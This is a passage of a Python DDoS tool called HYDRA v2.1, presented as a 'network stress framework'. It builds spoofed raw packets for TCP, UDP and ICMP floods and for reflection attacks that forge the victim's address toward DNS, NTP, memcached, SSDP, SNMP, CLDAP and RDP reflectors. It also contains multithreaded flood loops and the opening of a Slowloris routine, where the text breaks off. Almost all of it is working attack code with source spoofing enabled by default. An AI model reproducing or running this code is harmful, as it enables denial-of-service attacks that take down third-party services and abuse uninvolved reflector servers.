#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║  HYDRA v2.1 — APEX NETWORK STRESS FRAMEWORK  +  GUI                        ║
║                                                                              ║
║  L3: TCP(SYN/ACK/RST/FIN/XMAS/NULL/wSYN/ACKstorm/ECN/URG/Frag/Mimic)      ║
║      UDP(flood/frag/pseudo-DNS/pseudo-NTP/pseudo-QUIC/junk-port-sweep)      ║
║      ICMP(echo/unreachable/redirect/timestamp/smurf/oversized)              ║
║  AMP: DNS · NTP · Memcached · CHARGEN · SSDP · SNMP · LDAP · RDP · CLDAP  ║
║  L7:  Slowloris · RUDY · HTTP-flood · TLS-flood · HTTP/2-RST · WebSocket   ║
║  GUI: Run with --gui flag or no arguments for the GUI                       ║
╚══════════════════════════════════════════════════════════════════════════════╝

requires: python 3.11+ | root/admin | linux recommended
optional: pip install scapy cryptography requests
gui:      python hydra2.py --gui
cli:      python hydra2.py -t targets.txt -m syn -T 32 -d 60
"""

import argparse, ctypes, hashlib, ipaddress, itertools, json, logging
import os, queue, random, signal, socket, ssl, struct, sys
import threading, time
import tkinter as tk
import tkinter.font as tkfont
from collections import defaultdict, deque
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from enum import IntFlag
from typing import Callable, Optional

LOG = logging.getLogger("HYDRA")
logging.basicConfig(
    level=logging.INFO,
    format="\033[90m%(asctime)s\033[0m \033[1m[%(levelname)s]\033[0m %(message)s",
    datefmt="%H:%M:%S"
)

# ═══════════════════════════════════════════════════════════════════
#  TCP FLAG CONSTANTS
# ═══════════════════════════════════════════════════════════════════

class F(IntFlag):
    FIN=0x001; SYN=0x002; RST=0x004; PSH=0x008
    ACK=0x010; URG=0x020; ECE=0x040; CWR=0x080

# ═══════════════════════════════════════════════════════════════════
#  GLOBAL CONFIG
# ═══════════════════════════════════════════════════════════════════

@dataclass
class Config:
    targets          : list  = field(default_factory=list)
    port             : int   = 80
    randomize_port   : bool  = True
    port_range       : tuple = (1, 65535)
    rate             : int   = 100_000
    threads          : int   = 32
    burst            : int   = 0
    burst_interval   : float = 0.5
    duration         : int   = 0
    spoof_src        : bool  = True
    randomize_ttl    : bool  = True
    fragment         : bool  = False
    frag_size        : int   = 8
    payload_size     : int   = 1024
    tcp_flags        : int   = int(F.SYN)
    tcp_window       : int   = 65535
    tcp_mss          : int   = 1460
    mode             : str   = "both"
    rotate_flags     : bool  = False
    http_host        : str   = ""
    http_path        : str   = "/"
    http_method      : str   = "GET"
    user_agents_file : str   = ""
    slowloris_conns  : int   = 500
    tls_port         : int   = 443
    amp_servers      : list  = field(default_factory=list)
    dns_resolvers    : list  = field(default_factory=list)
    ntp_servers      : list  = field(default_factory=list)
    stats_interval   : float = 1.0
    output_json      : str   = ""
    verbose          : bool  = False
    log_file         : str   = ""
    send_buf         : int   = 2**23
    recv_buf         : int   = 2**21
    max_errors       : int   = 50_000
    socket_timeout   : float = 3.0

CFG = Config()

# ═══════════════════════════════════════════════════════════════════
#  PAYLOAD POOL
# ═══════════════════════════════════════════════════════════════════

class PayloadPool:
    def __init__(self, count=256, max_size=65507):
        self._pool  = [os.urandom(max_size) for _ in range(count)]
        self._count = count
        self._pos   = itertools.count()

    def get(self, size=1024) -> bytes:
        size = max(0, min(size, len(self._pool[0])))
        return self._pool[next(self._pos) % self._count][:size]

    def rand(self, lo=64, hi=1024) -> bytes:
        return self.get(random.randint(lo, hi))

    def pattern(self, size, byte=0x41) -> bytes:
        return bytes([byte] * size)

    # FIX: was broken for size < 256
    def incremental(self, size) -> bytes:
        base = bytes(range(256))
        reps = size // 256
        rem  = size % 256
        return base * reps + base[:rem]

    def dns_query(self, qtype=255) -> bytes:
        sub  = hashlib.md5(os.urandom(4)).hexdigest()[:12]
        txid = random.randint(0, 65535)
        hdr  = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
        label= sub.encode()
        name = bytes([len(label)]) + label + b'\x07example\x03com\x00'
        q    = struct.pack("!HH", qtype, 1)
        return hdr + name + q

    def ntp_monlist(self) -> bytes:
        return b'\x17\x00\x03\x2a' + b'\x00' * 4

    def snmp_getbulk(self) -> bytes:
        community = b'public'
        oid = b'\x30\x82\x00\x1d\x06\x08\x2b\x06\x01\x02\x01\x01\x01\x00\x05\x00'
        pdu = (b'\xa5\x1e' + b'\x02\x01\x00' * 3 + b'\x02\x01\x0a'
               + b'\x30\x0e' + oid)
        inner = (b'\x02\x01\x01' + b'\x04' + bytes([len(community)])
                 + community + pdu)
        msg = b'\x30' + bytes([len(inner) + 2]) + inner
        return msg

    def memcached_stats(self) -> bytes:
        return b'\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n'

    def chargen_trigger(self) -> bytes:
        return os.urandom(1)

    def ssdp_msearch(self) -> bytes:
        return (b"M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\n"
                b'MAN:"ssdp:discover"\r\nMX:1\r\nST:ssdp:all\r\n\r\n')

    def ldap_searchreq(self) -> bytes:
        return (b'\x30\x25\x02\x01\x01\x63\x20\x04\x00\x0a\x01\x00\x0a\x01\x00'
                b'\x02\x01\x00\x02\x01\x00\x01\x01\x00'
                b'\x87\x0b\x6f\x62\x6a\x65\x63\x74\x43\x6c\x61\x73\x73\x30\x00')

    def rdp_conn(self) -> bytes:
        return (b'\x03\x00\x00\x2c\x27\xe0\x00\x00\x00\x00\x00'
                b'\x43\x6f\x6f\x6b\x69\x65\x3a\x20\x6d\x73\x74\x73\x68\x61\x73\x68\x3d'
                b'\x55\x73\x65\x72\x0d\x0a')

    def quic_initial(self) -> bytes:
        dcid = os.urandom(8); scid = os.urandom(8); token = b''
        hdr  = (bytes([0xc0]) + b'\x00\x00\x00\x01'
                + bytes([len(dcid)]) + dcid
                + bytes([len(scid)]) + scid
                + bytes([len(token)]) + token)
        return hdr + os.urandom(1162)

    def ws_handshake(self, host: str) -> bytes:
        key = hashlib.b64encode(os.urandom(16)).decode()
        return (f"GET / HTTP/1.1\r\nHost: {host}\r\nUpgrade: websocket\r\n"
                f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\n"
                f"Sec-WebSocket-Version: 13\r\n\r\n").encode()


POOL = PayloadPool(256, 65507)

# ═══════════════════════════════════════════════════════════════════
#  IP UTILITIES
# ═══════════════════════════════════════════════════════════════════

_RESERVED = [ipaddress.ip_network(n) for n in (
    "0.0.0.0/8", "10.0.0.0/8", "100.64.0.0/10", "127.0.0.0/8",
    "169.254.0.0/16", "172.16.0.0/12", "192.168.0.0/16",
    "224.0.0.0/4", "240.0.0.0/4", "255.255.255.255/32")]

def rand_ip() -> str:
    while True:
        ip = (f"{random.randint(1,223)}.{random.randint(0,255)}"
              f".{random.randint(0,255)}.{random.randint(1,254)}")
        a = ipaddress.ip_address(ip)
        if not any(a in net for net in _RESERVED):
            return ip

def rand_ttl()  -> int: return random.choice([32, 64, 128, 255])
def rand_port() -> int: return random.randint(*CFG.port_range)
def src_ip()    -> str: return rand_ip() if CFG.spoof_src else ""
def ttl()       -> int: return rand_ttl() if CFG.randomize_ttl else 64

def dport(override=0) -> int:
    if override:
        return override
    return rand_port() if CFG.randomize_port else CFG.port

# ═══════════════════════════════════════════════════════════════════
#  CHECKSUM
# ═══════════════════════════════════════════════════════════════════

def cksum(data: bytes) -> int:
    if len(data) % 2:
        data += b'\x00'
    s = sum((data[i] << 8) + data[i+1] for i in range(0, len(data), 2))
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return ~s & 0xFFFF

# ═══════════════════════════════════════════════════════════════════
#  RAW HEADER BUILDERS
# ═══════════════════════════════════════════════════════════════════

# FIX: total field = IP header (20) + payload_len (which already includes
#      the transport header + data).  Original had off-by-one on fragment path.
def mk_ip(src, dst, proto, payload_len, _ttl=64,
          frag_id=0, frag_off=0, df=False) -> bytes:
    ver_ihl = (4 << 4) | 5
    total   = 20 + payload_len
    fid     = frag_id or random.randint(0, 65535)
    flags_off = ((0x4000 if df else 0) | (frag_off & 0x1FFF))
    hdr = struct.pack("!BBHHHBBH4s4s",
                      ver_ihl, 0, total, fid, flags_off, _ttl, proto, 0,
                      socket.inet_aton(src), socket.inet_aton(dst))
    chk = cksum(hdr)
    return struct.pack("!BBHHHBBH4s4s",
                       ver_ihl, 0, total, fid, flags_off, _ttl, proto, chk,
                       socket.inet_aton(src), socket.inet_aton(dst))

def mk_tcp(si, di, sp, dp, seq, ack_n, flags, payload,
           win=65535, urg=0, opts=b"") -> bytes:
    if opts:
        opts += b'\x00' * ((4 - len(opts) % 4) % 4)
    doff    = (5 + len(opts) // 4) << 4
    tcp_len = 20 + len(opts) + len(payload)
    pseudo  = struct.pack("!4s4sBBH",
                          socket.inet_aton(si), socket.inet_aton(di),
                          0, 6, tcp_len)
    tmp = struct.pack("!HHIIBBHHH", sp, dp, seq, ack_n, doff, flags, win, 0, urg) + opts
    chk = cksum(pseudo + tmp + payload)
    return struct.pack("!HHIIBBHHH",
                       sp, dp, seq, ack_n, doff, flags, win, chk, urg) + opts

def mk_udp(si, di, sp, dp, payload) -> bytes:
    ln     = 8 + len(payload)
    pseudo = struct.pack("!4s4sBBH",
                         socket.inet_aton(si), socket.inet_aton(di),
                         0, 17, ln)
    tmp = struct.pack("!HHHH", sp, dp, ln, 0)
    chk = cksum(pseudo + tmp + payload)
    return struct.pack("!HHHH", sp, dp, ln, chk)

def mk_icmp(type_, code, payload, id_=0, seq=0) -> bytes:
    if type_ in (8, 13, 15, 17):
        raw = struct.pack("!BBH", type_, code, 0) + struct.pack("!HH", id_, seq) + payload
        chk = cksum(raw)
        return struct.pack("!BBHHH", type_, code, chk, id_, seq) + payload
    raw = struct.pack("!BBH", type_, code, 0) + payload
    chk = cksum(raw)
    return struct.pack("!BBH", type_, code, chk) + payload

# ═══════════════════════════════════════════════════════════════════
#  SOCKET FACTORY
# ═══════════════════════════════════════════════════════════════════

def raw_sock() -> socket.socket:
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, CFG.send_buf)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, CFG.recv_buf)
    s.setblocking(False)
    return s

def tcp_conn(dst, port, timeout=3.0) -> Optional[socket.socket]:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((dst, port))
        return s
    except Exception:
        return None

def tls_conn(dst, port, timeout=3.0) -> Optional[ssl.SSLSocket]:
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode    = ssl.CERT_NONE
        s = socket.create_connection((dst, port), timeout=timeout)
        return ctx.wrap_socket(s, server_hostname=dst)
    except Exception:
        return None

# ═══════════════════════════════════════════════════════════════════
#  PACKET FACTORY
# ═══════════════════════════════════════════════════════════════════

class PF:
    @staticmethod
    def tcp_syn(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.SYN), b"", CFG.tcp_window)
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_syn_opts(dst, dp):
        si  = src_ip(); sp = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        ts  = int(time.time()) & 0xFFFFFFFF
        opts = (b'\x02\x04' + struct.pack("!H", CFG.tcp_mss)
                + b'\x04\x02'
                + b'\x08\x0a' + struct.pack("!II", ts, 0)
                + b'\x01' + b'\x03\x03\x08')
        t = mk_tcp(si, dst, sp, dp, seq, 0, int(F.SYN), b"", CFG.tcp_window, opts=opts)
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_ack(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        an  = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, an, int(F.ACK), b"")
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_ack_data(dst, dp):
        si  = src_ip(); sp = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        an  = random.randint(0, 0xFFFFFFFF)
        pl  = POOL.rand(64, 512)
        t   = mk_tcp(si, dst, sp, dp, seq, an, int(F.ACK | F.PSH), pl)
        return mk_ip(si, dst, 6, len(t) + len(pl), ttl()) + t + pl

    @staticmethod
    def tcp_rst(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.RST), b"")
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_fin(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.FIN | F.ACK), b"")
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_xmas(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.FIN | F.PSH | F.URG), b"")
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_null(dst, dp):
        si = src_ip(); sp = rand_port()
        t  = mk_tcp(si, dst, sp, dp, 0, 0, 0, b"")
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_ecn(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.SYN | F.ECE | F.CWR), b"")
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_urg(dst, dp):
        si  = src_ip(); sp = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        pl  = POOL.rand(32, 128)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.URG | F.PSH), pl, urg=len(pl))
        return mk_ip(si, dst, 6, len(t) + len(pl), ttl()) + t + pl

    @staticmethod
    def tcp_mimic_http(dst, dp):
        si   = src_ip(); sp = rand_port()
        seq  = random.randint(0, 0xFFFFFFFF)
        host = CFG.http_host or dst
        pl   = (f"GET {CFG.http_path} HTTP/1.1\r\nHost: {host}\r\n"
                f"User-Agent: {_rand_ua()}\r\nAccept: */*\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        t = mk_tcp(si, dst, sp, dp, seq, 0, int(F.SYN | F.PSH), pl)
        return mk_ip(si, dst, 6, len(t) + len(pl), ttl()) + t + pl

    @staticmethod
    def tcp_zero_window(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.SYN), b"", win=0)
        return mk_ip(si, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_land(dst, dp):
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(dst, dst, dp, dp, seq, 0, int(F.SYN), b"")
        return mk_ip(dst, dst, 6, len(t), ttl()) + t

    @staticmethod
    def tcp_fragmented(dst, dp):
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        t   = mk_tcp(si, dst, sp, dp, seq, 0, int(F.SYN), b"", CFG.tcp_window)
        fid = random.randint(0, 65535)
        # FIX: frag_size is in 8-byte units per RFC 791
        fsz = max(CFG.frag_size * 8, 8)
        pkts = []; off = 0
        while off < len(t):
            chunk = t[off:off + fsz]
            more  = int((off + fsz) < len(t))
            fo    = (more << 13) | (off // 8)
            # FIX: payload_len = len(chunk), not len(t)
            ih = mk_ip(si, dst, 6, len(chunk), ttl(), fid, fo)
            pkts.append(ih + chunk)
            off += fsz
        return pkts

    @staticmethod
    def tcp_mixed(dst, dp):
        flags = random.choice([
            int(F.SYN), int(F.ACK), int(F.RST), int(F.FIN | F.ACK),
            int(F.PSH | F.ACK), int(F.SYN | F.ACK), int(F.URG),
            int(F.FIN | F.PSH | F.URG), int(F.ECE | F.CWR | F.SYN)
        ])
        si  = src_ip(); sp  = rand_port()
        seq = random.randint(0, 0xFFFFFFFF)
        pl  = POOL.rand(0, 128) if flags & int(F.PSH) else b""
        t   = mk_tcp(si, dst, sp, dp, seq, random.randint(0, 0xFFFFFFFF), flags, pl)
        return mk_ip(si, dst, 6, len(t) + len(pl), ttl()) + t + pl

    @staticmethod
    def udp_flood(dst, dp):
        si = src_ip(); sp = rand_port()
        pl = POOL.get(CFG.payload_size)
        u  = mk_udp(si, dst, sp, dp, pl)
        return mk_ip(si, dst, 17, len(u) + len(pl), ttl()) + u + pl

    @staticmethod
    def udp_junk_sweep(dst, dp):
        si  = src_ip(); sp  = rand_port()
        rdp = rand_port()
        pl  = POOL.rand(32, 512)
        u   = mk_udp(si, dst, sp, rdp, pl)
        return mk_ip(si, dst, 17, len(u) + len(pl), ttl()) + u + pl

    @staticmethod
    def udp_fragmented(dst, dp):
        si  = src_ip(); sp = rand_port()
        pl  = POOL.get(min(CFG.payload_size, 65000))
        u   = mk_udp(si, dst, sp, dp, pl)
        full = u + pl
        fid  = random.randint(0, 65535)
        fsz  = max(CFG.frag_size * 8, 8)
        pkts = []; off = 0
        while off < len(full):
            chunk = full[off:off + fsz]
            more  = int((off + fsz) < len(full))
            fo    = (more << 13) | (off // 8)
            pkts.append(mk_ip(si, dst, 17, len(chunk), ttl(), fid, fo) + chunk)
            off += fsz
        return pkts

    @staticmethod
    def udp_pseudo_dns(dst, dp):
        si = src_ip(); sp = rand_port()
        pl = POOL.dns_query(qtype=random.choice([255, 1, 28, 15, 2]))
        u  = mk_udp(si, dst, sp, 53, pl)
        return mk_ip(si, dst, 17, len(u) + len(pl), ttl()) + u + pl

    @staticmethod
    def udp_pseudo_ntp(dst, dp):
        si = src_ip(); sp = rand_port()
        pl = POOL.ntp_monlist()
        u  = mk_udp(si, dst, sp, 123, pl)
        return mk_ip(si, dst, 17, len(u) + len(pl), ttl()) + u + pl

    @staticmethod
    def udp_quic(dst, dp):
        si = src_ip(); sp = rand_port()
        pl = POOL.quic_initial()
        u  = mk_udp(si, dst, sp, dp, pl)
        return mk_ip(si, dst, 17, len(u) + len(pl), ttl()) + u + pl

    @staticmethod
    def icmp_echo(dst):
        si = src_ip(); pl = POOL.rand(32, 128)
        ic = mk_icmp(8, 0, pl, random.randint(0, 65535), random.randint(0, 65535))
        return mk_ip(si, dst, 1, len(ic), ttl()) + ic

    @staticmethod
    def icmp_unreachable(dst):
        si    = src_ip(); inner = os.urandom(28)
        ic    = mk_icmp(3, random.randint(0, 15), inner)
        return mk_ip(si, dst, 1, len(ic), ttl()) + ic

    @staticmethod
    def icmp_redirect(dst):
        si      = src_ip(); gw = rand_ip(); inner = os.urandom(28)
        payload = socket.inet_aton(gw) + inner
        ic      = mk_icmp(5, 1, payload)
        return mk_ip(si, dst, 1, len(ic), ttl()) + ic

    @staticmethod
    def icmp_timestamp(dst):
        si = src_ip(); ts = int(time.time() * 1000) & 0xFFFFFFFF
        pl = struct.pack("!III", ts, 0, 0)
        ic = mk_icmp(13, 0, pl)
        return mk_ip(si, dst, 1, len(ic), ttl()) + ic

    @staticmethod
    def icmp_oversized(dst):
        si = src_ip(); pl = POOL.get(65000)
        ic = mk_icmp(8, 0, pl)
        return mk_ip(si, dst, 1, len(ic), 64) + ic

    # AMP — FIX: src=target, dst=reflector; sendto key is reflector IP
    @staticmethod
    def amp_dns(target, reflector):
        pl = POOL.dns_query(255)
        u  = mk_udp(target, reflector, rand_port(), 53, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_ntp(target, reflector):
        pl = POOL.ntp_monlist()
        u  = mk_udp(target, reflector, rand_port(), 123, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_memcached(target, reflector):
        pl = POOL.memcached_stats()
        u  = mk_udp(target, reflector, rand_port(), 11211, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_chargen(target, reflector):
        pl = POOL.chargen_trigger()
        u  = mk_udp(target, reflector, rand_port(), 19, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_ssdp(target, reflector):
        pl = POOL.ssdp_msearch()
        u  = mk_udp(target, reflector, rand_port(), 1900, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_snmp(target, reflector):
        pl = POOL.snmp_getbulk()
        u  = mk_udp(target, reflector, rand_port(), 161, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_cldap(target, reflector):
        pl = POOL.ldap_searchreq()
        u  = mk_udp(target, reflector, rand_port(), 389, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

    @staticmethod
    def amp_rdp(target, reflector):
        pl = POOL.rdp_conn()
        u  = mk_udp(target, reflector, rand_port(), 3389, pl)
        return mk_ip(target, reflector, 17, len(u) + len(pl)) + u + pl, reflector

# ═══════════════════════════════════════════════════════════════════
#  USER AGENTS
# ═══════════════════════════════════════════════════════════════════

_UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1) AppleWebKit/605.1.15 Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1_2 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36",
    "curl/8.4.0", "python-requests/2.31.0", "Go-http-client/2.0",
    "okhttp/4.11.0", "Wget/1.21.4",
]
def _rand_ua() -> str: return random.choice(_UA_LIST)

# ═══════════════════════════════════════════════════════════════════
#  ADAPTIVE RATE + BURST
# ═══════════════════════════════════════════════════════════════════

class AdaptiveRate:
    """FIX: use perf_counter; fix oscillation in correction math."""
    def __init__(self, target_pps: int):
        self._target   = max(target_pps, 1)
        self._interval = 1.0 / self._target
        self._next     = time.perf_counter()
        self._sent     = 0
        self._window   = time.perf_counter()

    def wait(self):
        now = time.perf_counter()
        gap = self._next - now
        if gap > 0:
            time.sleep(gap)
        self._next = time.perf_counter() + self._interval

    def adaptive_wait(self):
        self._sent += 1
        elapsed = time.perf_counter() - self._window
        if elapsed >= 1.0:
            actual = self._sent / elapsed
            # dampened PID-like correction to avoid oscillation
            err = actual - self._target
            self._interval = max(self._interval * (1 + 0.01 * (err / self._target)), 1e-9)
            self._sent  = 0
            self._window = time.perf_counter()
        self.wait()


class BurstScheduler:
    def __init__(self, burst_size, interval):
        self.burst_size = burst_size
        self.interval   = interval
        self._count     = 0

    def should_sleep(self) -> bool:
        self._count += 1
        if self._count >= self.burst_size:
            self._count = 0
            return True
        return False

# ═══════════════════════════════════════════════════════════════════
#  STATS ENGINE
# ═══════════════════════════════════════════════════════════════════

class Stats:
    _COLORS = {
        "SYN": "\033[92m", "ACK": "\033[94m", "RST": "\033[91m",
        "UDP": "\033[93m", "ICMP": "\033[95m", "AMP": "\033[96m",
        "L7":  "\033[97m", "SLOW": "\033[90m",
    }
    _RST = "\033[0m"; _BLD = "\033[1m"

    def __init__(self, window=10):
        self._lock    = threading.Lock()
        self.sent     = defaultdict(int)
        self.errors   = defaultdict(int)
        self.bytes_tx = defaultdict(int)
        self._prev_p  = defaultdict(int)
        self._prev_b  = defaultdict(int)
        self._pps_win = defaultdict(lambda: deque(maxlen=window))
        self._bps_win = defaultdict(lambda: deque(maxlen=window))
        self._last_tick = time.monotonic()
        self.start      = time.monotonic()
        self.peak_pps   = 0.0
        self.peak_bps   = 0.0
        self.total_pkts = 0

    def record(self, proto, nbytes):
        with self._lock:
            self.sent[proto]     += 1
            self.bytes_tx[proto] += nbytes
            self.total_pkts      += 1

    def err(self, proto):
        with self._lock:
            self.errors[proto] += 1

    # FIX: all reads inside the lock
    def tick(self):
        now = time.monotonic()
        dt  = max(now - self._last_tick, 0.001)
        with self._lock:
            tp = tb = 0.0
            for p in list(self.sent.keys()):
                dp  = self.sent[p]     - self._prev_p[p]
                db  = self.bytes_tx[p] - self._prev_b[p]
                pps = dp / dt
                bps = db / dt * 8
                self._pps_win[p].append(pps)
                self._bps_win[p].append(bps)
                self._prev_p[p] = self.sent[p]
                self._prev_b[p] = self.bytes_tx[p]
                tp += pps; tb += bps
            if tp > self.peak_pps: self.peak_pps = tp
            if tb > self.peak_bps: self.peak_bps = tb
            self._last_tick = now

    def report(self) -> str:
        elapsed = max(time.monotonic() - self.start, 0.001)
        W = 70
        lines = [
            f"\n\033[90m{'─'*W}\033[0m",
            f"{self._BLD}  HYDRA v2.1 — LIVE{self._RST}  │  elapsed: {self._BLD}{elapsed:.1f}s{self._RST}"
            f"  │  total: {self._BLD}{self.total_pkts:,}{self._RST} pkts",
            f"\033[90m{'─'*W}\033[0m",
            f"  {'PROTO':<8}  {'PPS':>10}  {'AVG':>10}  {'Mbps':>8}  {'PKTS':>13}  {'ERR':>8}",
            f"\033[90m{'─'*W}\033[0m",
        ]
        with self._lock:
            for p in sorted(self.sent.keys()):
                cur_p = self._pps_win[p][-1] if self._pps_win[p] else 0
                avg_p = (sum(self._pps_win[p]) / len(self._pps_win[p])
                         if self._pps_win[p] else 0)
                cur_b = self._bps_win[p][-1] if self._bps_win[p] else 0
                col   = next((v for k, v in self._COLORS.items() if p.startswith(k)), "")
                lines.append(
                    f"  {col}{p:<8}{self._RST}  {cur_p:>10,.0f}  {avg_p:>10,.0f}  "
                    f"{cur_b/1e6:>8.2f}  {self.sent[p]:>13,}  {self.errors.get(p,0):>8,}"
                )
            tot_pps  = sum(w[-1] for w in self._pps_win.values() if w)
            tot_mbps = sum(w[-1] for w in self._bps_win.values() if w) / 1e6
            total_b  = sum(self.bytes_tx.values())
        lines += [
            f"\033[90m{'─'*W}\033[0m",
            f"  {self._BLD}{'TOTAL':<8}{self._RST}  {tot_pps:>10,.0f}  {'':>10}  {tot_mbps:>8.2f}  {self.total_pkts:>13,}",
            f"  peak pps: {self._BLD}{self.peak_pps:,.0f}{self._RST}"
            f"  │  peak Mbps: {self._BLD}{self.peak_bps/1e6:.2f}{self._RST}"
            f"  │  TX: {self._BLD}{_human(total_b)}{self._RST}",
            f"\033[90m{'─'*W}\033[0m\n",
        ]
        return "\n".join(lines)

    def to_dict(self) -> dict:
        elapsed = max(time.monotonic() - self.start, 0.001)
        with self._lock:
            return {
                "elapsed":    round(elapsed, 2),
                "total_pkts": self.total_pkts,
                "peak_pps":   round(self.peak_pps, 2),
                "peak_mbps":  round(self.peak_bps / 1e6, 4),
                "protocols":  {
                    p: {
                        "sent":   self.sent[p],
                        "errors": self.errors.get(p, 0),
                        "bytes":  self.bytes_tx[p],
                    }
                    for p in self.sent
                },
            }

STATS = Stats()

def _human(n) -> str:
    for u in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024: return f"{n:.2f}{u}"
        n /= 1024
    return f"{n:.2f}PB"

# ═══════════════════════════════════════════════════════════════════
#  CORE FLOOD LOOP
# ═══════════════════════════════════════════════════════════════════

def _loop(proto, builder, dst, stop: threading.Event):
    try:
        sock = raw_sock()
    except PermissionError:
        LOG.error("root/admin required for raw socket")
        return
    except OSError as e:
        LOG.error(f"socket error: {e}")
        return

    rate  = AdaptiveRate(CFG.rate)
    burst = BurstScheduler(CFG.burst, CFG.burst_interval) if CFG.burst > 0 else None
    dl    = (time.monotonic() + CFG.duration) if CFG.duration > 0 else None
    errs  = 0

    while not stop.is_set():
        if dl and time.monotonic() >= dl:
            stop.set(); break
        if errs >= CFG.max_errors:
            LOG.warning(f"{proto}/{dst} hit max errors — retiring thread")
            break

        pkt  = builder()
        pkts = pkt if isinstance(pkt, list) else [pkt]
        for p in pkts:
            try:
                sock.sendto(p, (dst, 0))
                STATS.record(proto, len(p))
            except BlockingIOError:
                pass
            except OSError:
                STATS.err(proto)
                errs += 1

        if burst:
            if burst.should_sleep():
                time.sleep(CFG.burst_interval)
        else:
            rate.adaptive_wait()

    try:
        sock.close()
    except Exception:
        pass


# FIX: amp builder now returns (pkt, reflector) tuple
def _amp_loop(proto, builder, target, servers, stop: threading.Event):
    try:
        sock = raw_sock()
    except (PermissionError, OSError) as e:
        LOG.error(f"amp socket: {e}")
        return

    rate = AdaptiveRate(CFG.rate)
    dl   = (time.monotonic() + CFG.duration) if CFG.duration > 0 else None

    while not stop.is_set():
        if dl and time.monotonic() >= dl:
            stop.set(); break

        srv = random.choice(servers)
        try:
            result = builder(target, srv)
            pkt, reflector = result  # unpacked correctly
            sock.sendto(pkt, (reflector, 0))
            STATS.record(proto, len(pkt))
        except (BlockingIOError, OSError):
            STATS.err(proto)
        except Exception:
            STATS.err(proto)

        rate.adaptive_wait()

    try:
        sock.close()
    except Exception:
        pass

# ═══════════════════════════════════════════════════════════════════
#  L7 THREADS
# ═══════════════════════════════════════════════════════════════════

def _slowloris(dst, stop: threading.Event):
    port = CFG.port; host = CFG.http_host or dst; socks = []

    def _open():
        s = tcp_conn(dst, port, CFG.socket_timeout)
        if s:
            try:
                s.send((
                    f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\n"
                    f"Host: {host}\r\nUser-Agent: {_rand_ua()}\r\n"
                    f"Accept-Encoding: gzip, deflate\r\nAccept: */*\r\n"
